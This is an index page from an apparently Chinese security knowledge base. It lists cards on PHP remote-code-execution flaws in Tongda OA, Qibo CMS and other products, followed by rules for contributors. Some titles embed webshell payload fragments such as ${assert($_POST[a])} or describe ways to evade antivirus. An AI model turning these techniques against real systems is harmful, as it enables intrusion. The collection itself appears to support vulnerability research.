| [通达OA v11.8 appbuilder portal/gateway/getdata 前台命令执行：免登录 gateway 路由 + comtype=1 组件 GetData 进入 toUtf8 的 iconv eval 单引号逃逸](web-php-rce-tongda-oa-appbuilder-getdata-portal-eval.md) | verified | high | 2026-11-12 |
| [通达OA v11.8 前台 api.ali.php 任意文件上传 + work.php 通配符路径穿越解析 JSON，iconv 宽字节逃逸单引号 eval 执行](web-php-rce-tongda-oa-api-ali-upload-work-php-json-eval-iconv.md) | verified | high | 2026-11-12 |
| [配置值进入序列化 PHP 缓存文件：字符串内嵌 <?php ?> 标签被 PHP 解析执行，补丁加 exit 前缀修复](web-php-rce-serialized-cache-file-embedded-php-tag-exec.md) | verified | high | 2026-12-14 |
| [金微手机商城 install.php 表前缀未过滤写入 config.php：JSON 逃逸闭合后注入 PHP 代码执行](web-php-rce-jms-install-prefix-config-injection.md) | verified | low | 2026-11-18 |
| [防护程序按 .php 查杀 PHP 工具的绕过：被杀的 UDF 提权 PHP 工具改 .csproj 后缀上传不杀，再 PHP include 该文件照常执行](web-php-rce-webshell-extension-csproj-rename-include-evasion.md) | verified | medium | 2026-12-16 |
| [防病毒管控台 PageController 无鉴权 cmd 参数 exec 直接命令执行并回显](web-php-rce-esm-console-page-controller-cmd-exec.md) | verified | high | 2026-11-08 |
| [黑名单参数被写入 PHP 文件形成持久化 webshell：用自增拼出 $_GET['_']($_GET['__']) 绕过无字母数字过滤](web-php-rce-no-alnum-self-increment-webshell-file-write.md) | verified | high | 2026-12-14 |
| [齐博 CMS v7 变量覆盖改数据库连接参数指向攻击者 MySQL：jf.php 对表字段 eval 注入写 WebShell](web-php-rce-qibo-cms-variable-overwrite-eval-db-webshell.md) | verified | medium | 2026-11-15 |
| [齐博CMS 后台栏目名写 data/guide_fid.php getshell：添加栏目名 ${assert($_POST[a])} 进入双引号 PHP 字符串插值求值](web-php-rce-qibo-cms-admin-guide-fid-column-name-assert-interpolation.md) | verified | high | 2026-12-20 |
<!-- AUTO-INDEX:END -->

## 新增规范

- 一张卡只描述一个场景/技巧，文件名使用英文 kebab-case。
- frontmatter 必填字段见 `PLAN.md` 第 6 节。
- 新增前必须运行 `python tools/kb.py dedup --draft <file>`。
- 写完后运行 `python tools/kb.py validate`。
